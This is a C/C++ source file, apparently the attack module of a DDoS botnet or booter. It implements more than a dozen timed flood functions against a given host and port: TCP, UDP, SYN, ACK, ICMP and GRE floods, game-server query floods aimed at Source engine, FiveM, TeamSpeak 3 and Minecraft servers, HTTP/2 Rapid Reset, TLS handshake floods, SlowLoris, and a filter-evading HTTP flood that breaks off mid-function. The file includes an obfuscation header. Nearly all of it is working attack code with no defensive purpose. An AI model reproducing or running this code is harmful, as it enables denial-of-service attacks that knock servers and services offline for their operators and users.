#include <sys/syscall.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <netinet/udp.h>
#include <arpa/inet.h>
#include <netinet/ip_icmp.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <time.h>
#include <pthread.h>
#include "../include/obfusheader.h"

static thread_local uint32_t Rs = 0;

static inline uint32_t RngFast(void) {
	Rs ^= Rs << 13; Rs ^= Rs >> 17; Rs ^= Rs << 5;
	return Rs;
}

static inline void SeedRng(void) {
	if (Rs != 0) return;
	struct timespec Ts;
	syscall(SYS_clock_gettime, 1, &Ts);
	Rs = (uint32_t)(Ts.tv_nsec ^ Ts.tv_sec ^ (syscall(SYS_gettid) << 7));
	if (Rs == 0) Rs = 0xC0DE533C;
	RngFast();
}

static inline void SleepUs(long Us) {
	struct timespec Ts = {Us / 1000000L, (Us % 1000000L) * 1000L};
	syscall(SYS_nanosleep, &Ts, 0);
}

static void SockbufMax(int S) {
	for (int I = 20; I >= 1; I--) {
		int Sz = (1 << I) * 1024;
		syscall(SYS_setsockopt, S, SOL_SOCKET, SO_SNDBUF, &Sz, sizeof(Sz));
	}
}

struct pollfd { int fd; short events; short revents; };

static uint16_t Csum(void *Buf, int Len) {
	uint32_t Sum = 0; uint16_t *P = (uint16_t *)Buf;
	while (Len > 1) { Sum += *P++; Len -= 2; }
	if (Len) Sum += *(uint8_t *)P;
	Sum = (Sum >> 16) + (Sum & 0xFFFF); Sum += (Sum >> 16);
	return (uint16_t)~Sum;
}

struct IcmpHdrRaw { uint8_t Type; uint8_t Code; uint16_t Check; uint16_t Id; uint16_t Seq; };

static void UdpSendBatch(int S, const struct sockaddr_in *Target, const void *Payloads[], const int *PLens, int N) {
	struct mmsghdr M[64]; struct iovec Iov[64];
	for (int J = 0; J < N; J++) {
		Iov[J].iov_base = (void *)Payloads[J]; Iov[J].iov_len = PLens[J];
		M[J].msg_hdr.msg_name = (void *)Target; M[J].msg_hdr.msg_namelen = sizeof(*Target);
		M[J].msg_hdr.msg_iov = &Iov[J]; M[J].msg_hdr.msg_iovlen = 1;
		M[J].msg_hdr.msg_control = 0; M[J].msg_hdr.msg_controllen = 0;
		M[J].msg_hdr.msg_flags = 0; M[J].msg_len = 0;
	}
	syscall(SYS_sendmmsg, S, M, N, 0);
}

static void RawSendBatch(int S, const struct sockaddr_in *Target, char *Pkt, int PktSz, int N) {
	struct mmsghdr M[64]; struct iovec Iov[64]; char Bufs[64][128];
	for (int J = 0; J < N; J++) {
		memcpy(Bufs[J], Pkt, PktSz);
		Iov[J].iov_base = Bufs[J]; Iov[J].iov_len = PktSz;
		M[J].msg_hdr.msg_name = (void *)Target; M[J].msg_hdr.msg_namelen = sizeof(*Target);
		M[J].msg_hdr.msg_iov = &Iov[J]; M[J].msg_hdr.msg_iovlen = 1;
		M[J].msg_hdr.msg_control = 0; M[J].msg_hdr.msg_controllen = 0;
		M[J].msg_hdr.msg_flags = 0; M[J].msg_len = 0;
	}
	syscall(SYS_sendmmsg, S, M, N, 0);
}

extern "C" int TcpFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	unsigned char Pld[256];
	for (int I = 0; I < (int)sizeof(Pld); I++) Pld[I] = (unsigned char)(RngFast() & 0xFF);
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int Socks[256]; int N = 0;
		for (int I = 0; I < 256; I++) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S < 0) continue;
			int One = 1; int Sndbuf = 256*1024;
			syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_SNDBUF, &Sndbuf, sizeof(Sndbuf));
			struct linger Sl = {1, 0};
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
			syscall(SYS_fcntl, S, F_SETFL, O_NONBLOCK);
			syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target));
			Socks[N++] = S;
		}
		struct pollfd Pfds[256];
		for (int I = 0; I < N; I++) { Pfds[I].fd = Socks[I]; Pfds[I].events = 0x004; }
		struct timespec To = {0, 50000000};
		syscall(SYS_ppoll, Pfds, N, &To, 0, 0);
		for (int I = 0; I < N; I++) {
			syscall(SYS_write, Socks[I], Pld, sizeof(Pld));
			syscall(SYS_close, Socks[I]);
		}
	}
	return 0;
}

extern "C" int UdpFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	unsigned char Pld[256];
	for (int I = 0; I < (int)sizeof(Pld); I++) Pld[I] = (unsigned char)(RngFast() & 0xFF);
	const void *Pls[64]; int Lens[64];
	for (int I = 0; I < 64; I++) { Pls[I] = Pld; Lens[I] = sizeof(Pld); }
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int SynFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int Socks[1024]; int N = 0;
		for (int I = 0; I < 1024; I++) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S < 0) break;
			int One = 1;
			syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
			SockbufMax(S);
			struct linger Sl = {1, 0};
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
			syscall(SYS_fcntl, S, F_SETFL, O_NONBLOCK);
			syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target));
			Socks[N++] = S;
		}
		for (int I = 0; I < N; I++) syscall(SYS_close, Socks[I]);
	}
	return 0;
}

extern "C" int AckFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int Socks[1024]; int N = 0;
		for (int I = 0; I < 1024; I++) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S < 0) break;
			int One = 1; int Sndbuf = 64*1024;
			syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_SNDBUF, &Sndbuf, sizeof(Sndbuf));
			struct linger Sl = {1, 0};
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
			syscall(SYS_fcntl, S, F_SETFL, O_NONBLOCK);
			syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target));
			Socks[N++] = S;
		}
		SleepUs(100);
		for (int I = 0; I < N; I++) { unsigned char Z = 0; syscall(SYS_sendto, Socks[I], &Z, 1, 0, 0, 0); syscall(SYS_close, Socks[I]); }
	}
	return 0;
}

extern "C" int IcmpFlood(const char *Host, int Port, int Duration) {
	(void)Port;
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_RAW, IPPROTO_ICMP);
	if (S < 0) return -1;
	SockbufMax(S);
	int One = 1;
	syscall(SYS_setsockopt, S, IPPROTO_IP, IP_HDRINCL, &One, sizeof(One));
	char Pkt[sizeof(struct iphdr) + sizeof(struct IcmpHdrRaw)];
	memset(Pkt, 0, sizeof(Pkt));
	struct iphdr *Iph = (struct iphdr *)Pkt;
	struct IcmpHdrRaw *Icmp = (struct IcmpHdrRaw *)(Pkt + sizeof(struct iphdr));
	Iph->version = 4; Iph->ihl = 5; Iph->tot_len = htons(sizeof(Pkt));
	Iph->ttl = 64; Iph->protocol = IPPROTO_ICMP; Iph->daddr = Target.sin_addr.s_addr;
	Icmp->Type = 8;
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		Iph->id = htons(RngFast() & 0xFFFF); Iph->saddr = 0;
		Icmp->Id = htons(RngFast() & 0xFFFF); Icmp->Seq = htons(RngFast() & 0xFFFF);
		Iph->check = 0; Iph->check = Csum(Iph, sizeof(struct iphdr));
		Icmp->Check = 0; Icmp->Check = Csum(Icmp, sizeof(struct IcmpHdrRaw));
		RawSendBatch(S, &Target, Pkt, sizeof(Pkt), 32);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int Vsel(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	static const unsigned char Q[] = "\xFF\xFF\xFF\xFF\x54\x53\x6F\x75\x72\x63\x65\x20\x45\x6E\x67\x69\x6E\x65\x20\x51\x75\x65\x72\x79\x00";
	static const unsigned char Q2[] = "\xFF\xFF\xFF\xFF\x56\x00\x00\x00\x00";
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	const void *Pls[64]; int Lens[64];
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		for (int I = 0; I < 64; I++) {
			if (RngFast() & 1) { Pls[I] = Q; Lens[I] = sizeof(Q) - 1; }
			else { Pls[I] = Q2; Lens[I] = sizeof(Q2) - 1; }
		}
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int UdpPps(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	unsigned char Pld[64];
	for (int I = 0; I < (int)sizeof(Pld); I++) Pld[I] = (unsigned char)(RngFast() & 0xFF);
	const void *Pls[64]; int Lens[64];
	for (int I = 0; I < 64; I++) { Pls[I] = Pld; Lens[I] = sizeof(Pld); }
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int OvhFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	unsigned char P0[64] = {0}; unsigned char P1[32];
	for (int I = 0; I < 32; I++) P1[I] = (unsigned char)(RngFast() & 0xFF);
	const void *Pls[64]; int Lens[64];
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		for (int I = 0; I < 64; I++) {
			if (RngFast() & 3) { Pls[I] = P1; Lens[I] = 32; }
			else { Pls[I] = P0; Lens[I] = 64; }
		}
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int FivemFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	static const char *Q1 = "getinfo xyz", *Q2 = "getinfo xxx";
	const void *Pls[64]; int Lens[64];
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		for (int I = 0; I < 64; I++) {
			if (RngFast() & 1) { Pls[I] = Q1; Lens[I] = 11; }
			else { Pls[I] = Q2; Lens[I] = 11; }
		}
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int Ts3Flood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	static const unsigned char P[] = "\x54\x53\x33\x49\x4E\x49\x54\x31";
	const void *Pls[64]; int Lens[64];
	for (int I = 0; I < 64; I++) { Pls[I] = P; Lens[I] = 8; }
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int HomeHold(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int Socks[2048] = {0}; int Count = 0;
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		if (Count < 2048) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S >= 0) { syscall(SYS_fcntl, S, F_SETFL, O_NONBLOCK); syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target)); Socks[Count++] = S; }
		}
		SleepUs(500);
	}
	for (int I = 0; I < Count; I++) syscall(SYS_close, Socks[I]);
	return 0;
}

extern "C" int MinecraftPing(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_DGRAM, 0);
	if (S < 0) return -1;
	SockbufMax(S);
	static const unsigned char P[] = "\x0F\x00\x2F\x09\x6C\x6F\x63\x61\x6C\x68\x6F\x73\x74\x63\x3D\xDD\x01\x01\x00";
	const void *Pls[64]; int Lens[64];
	for (int I = 0; I < 64; I++) { Pls[I] = P; Lens[I] = sizeof(P); }
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		UdpSendBatch(S, &Target, Pls, Lens, 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int RstFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int Socks[512]; int N = 0;
		for (int I = 0; I < 512; I++) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S < 0) break;
			int One = 1;
			syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
			struct linger Sl = {1, 0};
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
			syscall(SYS_fcntl, S, F_SETFL, O_NONBLOCK);
			syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target));
			Socks[N++] = S;
		}
		for (int I = 0; I < N; I++) syscall(SYS_close, Socks[I]);
	}
	return 0;
}

extern "C" int H2RapidReset(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	static const unsigned char Preface[] = {0x50,0x52,0x49,0x20,0x2a,0x20,0x48,0x54,0x54,0x50,0x2f,0x32,0x2e,0x30,0x0d,0x0a,0x0d,0x0a,0x53,0x4d,0x0d,0x0a,0x0d,0x0a};
	static const unsigned char Settings[] = {0x00,0x00,0x00,0x04,0x00,0x00,0x00,0x00,0x00};
	unsigned char HTmpl[2560]; unsigned char RTmpl[3328];
	for (uint32_t Sid = 1; Sid < 256; Sid += 2) {
		unsigned char *H = HTmpl + (Sid / 2) * 10;
		H[0]=0x00;H[1]=0x00;H[2]=0x01;H[3]=0x01;H[4]=0x04;
		H[5]=(Sid>>24)&0x7F;H[6]=(Sid>>16)&0xFF;H[7]=(Sid>>8)&0xFF;H[8]=Sid&0xFF;H[9]=0x82;
		unsigned char *R = RTmpl + (Sid / 2) * 13;
		R[0]=0x00;R[1]=0x00;R[2]=0x04;R[3]=0x03;R[4]=0x00;
		R[5]=(Sid>>24)&0x7F;R[6]=(Sid>>16)&0xFF;R[7]=(Sid>>8)&0xFF;R[8]=Sid&0xFF;
		R[9]=0x00;R[10]=0x00;R[11]=0x00;R[12]=0x08;
	}
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
		if (S < 0) continue;
		int One = 1;
		syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
		SockbufMax(S);
		struct linger Sl = {1, 0};
		syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
		if (syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target)) < 0) { syscall(SYS_close, S); continue; }
		syscall(SYS_write, S, Preface, sizeof(Preface));
		syscall(SYS_write, S, Settings, sizeof(Settings));
		syscall(SYS_write, S, HTmpl, 2560);
		syscall(SYS_write, S, RTmpl, 3328);
		syscall(SYS_close, S);
	}
	return 0;
}

extern "C" int TlsFlood(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port > 0 ? Port : 443);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	static const unsigned char Ch[] = {0x16,0x03,0x01,0x00,0x2F,0x01,0x00,0x00,0x2B,0x03,0x03,0xA1,0xB2,0xC3,0xD4,0xE5,0xF6,0x07,0x18,0x29,0x3A,0x4B,0x5C,0x6D,0x7E,0x8F,0x90,0x01,0x23,0x45,0x67,0x89,0xAB,0xCD,0xEF,0xFE,0xDC,0xBA,0x98,0x76,0x54,0x32,0x10,0x00,0x00,0x02,0xC0,0x2F,0x01,0x00,0x00,0x00};
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int Socks[128]; int N = 0;
		for (int I = 0; I < 128; I++) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S < 0) break;
			int One = 1;
			syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
			SockbufMax(S);
			struct linger Sl = {1, 0};
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
			syscall(SYS_fcntl, S, F_SETFL, O_NONBLOCK);
			syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target));
			Socks[N++] = S;
		}
		for (int I = 0; I < N; I++) { syscall(SYS_write, Socks[I], Ch, sizeof(Ch)); syscall(SYS_close, Socks[I]); }
	}
	return 0;
}

extern "C" int SlowLoris(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int Hl = 0; while (Host[Hl]) Hl++;
	char H0[512]; int Off = 0;
	memcpy(H0 + Off, "GET / HTTP/1.1\r\nHost: ", 20); Off += 20;
	memcpy(H0 + Off, Host, Hl); Off += Hl;
	memcpy(H0 + Off, "\r\nUser-Agent: Mozilla/5.0\x0d\x0a"
	                   "Accept: */*\x0d\x0a"
	                   "Connection: keep-alive\x0d\x0a", 61); Off += 61;
	int Socks[2048] = {0}; int Count = 0;
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		if (Count < 2048) {
			int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
			if (S < 0) continue;
			int One = 1;
			syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
			struct linger Sl = {1, 0};
			syscall(SYS_setsockopt, S, SOL_SOCKET, SO_LINGER, &Sl, sizeof(Sl));
			syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target));
			syscall(SYS_write, S, H0, Off);
			Socks[Count++] = S;
		}
		SleepUs(8000);
	}
	for (int I = 0; I < Count; I++) syscall(SYS_close, Socks[I]);
	return 0;
}

extern "C" int GreFlood(const char *Host, int Port, int Duration) {
	(void)Port;
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET;
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_RAW, 47);
	if (S < 0) return -1;
	SockbufMax(S);
	int One = 1;
	syscall(SYS_setsockopt, S, IPPROTO_IP, IP_HDRINCL, &One, sizeof(One));
	char Pkt[sizeof(struct iphdr) + 16];
	memset(Pkt, 0, sizeof(Pkt));
	struct iphdr *Iph = (struct iphdr *)Pkt;
	Iph->version = 4; Iph->ihl = 5; Iph->tot_len = htons(sizeof(Pkt));
	Iph->ttl = 64; Iph->protocol = 47; Iph->daddr = Target.sin_addr.s_addr;
	for (int I = 20; I < (int)sizeof(Pkt); I++) Pkt[I] = (char)(RngFast() & 0xFF);
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		Iph->id = htons(RngFast() & 0xFFFF); Iph->saddr = 0;
		Iph->check = 0; Iph->check = Csum(Iph, sizeof(struct iphdr));
		RawSendBatch(S, &Target, Pkt, sizeof(Pkt), 64);
	}
	syscall(SYS_close, S);
	return 0;
}

extern "C" int BypassHttp(const char *Host, int Port, int Duration) {
	SeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port > 0 ? Port : 80);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	static const char *Methods[] = {"GET","POST","HEAD","PUT","DELETE","OPTIONS","PATCH"};
	static const char *Paths[] = {"/","/api","/login","/wp-admin","/admin","/.env","/config","/api/v1","/graphql","/status","/health"};
	static const char *Uas[] = {"Mozilla/5.0 (Windows NT 10.0; Win64; x64)","Mozilla/5.0 (iPhone; CPU iPhone OS 16)","Mozilla/5.0 (Linux; Android 13)","Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15)","curl/7.88","Googlebot/2.1","python-requests/2.28",0};
	static const char *Accepts[] = {"text/html","application/json","*/*","application/xml","text/plain",0};
	static const char *Refs[] = {"https://google.com/","https://bing.com/","https://twitter.com/","https://youtube.com/",0};
	char HostHdr[256]; int Hl = 0; while (Host[Hl] && Hl < 250) Hl++;
	memcpy(HostHdr, Host, Hl); HostHdr[Hl] = 0;
	int Socks[512] = {0}; int Count = 0;
	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;
		int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
		if (S < 0) continue;
		int One = 1;
		syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
		SockbufMax(S);
		if (syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target)) < 0) { syscall(SYS_close, S); continue; }
		const char *Meth = Methods[RngFast() % 7];
		const char *Path = Paths[RngFast() % 11];
		int Mi = 0; while (Uas[Mi]) Mi++;
		const char *Ua = Uas[RngFast() % Mi];
		int Ai = 0; while (Accepts[Ai]) Ai++;
		const char *Ac = Accepts[RngFast() % Ai];
		int Ri = 0; while (Refs[Ri]) Ri++;
		const char *Rf = Refs[RngFast() % Ri];
		char Req[2048]; int Off = 0;
		memcpy(Req+Off, Meth, strlen(Meth)); Off += strlen(Meth); Req[Off++] = ' ';
		memcpy(Req+Off, Path, strlen(Path)); Off += strlen(Path);
		if (RngFast() & 1) { Req[Off++]='?'; Req[Off++]=(char)('a'+(RngFast()%26)); Req[Off++]='='; int Ql = 3+(int)(RngFast()%16); for (int Qi=0;Qi<Ql;Qi++) Req[Off++]=(char)('a'+(RngFast()%26)); }
		memcpy(Req+Off, " HTTP/1.1\r\nHost: ", 17); Off += 17;
		memcpy(Req+Off, HostHdr, Hl); Off += Hl;
		memcpy(Req+Off, "\r\nUser-Agent: ", 14); Off += 14;
		memcpy(Req+Off, Ua, strlen(Ua)); Off += strlen(Ua);
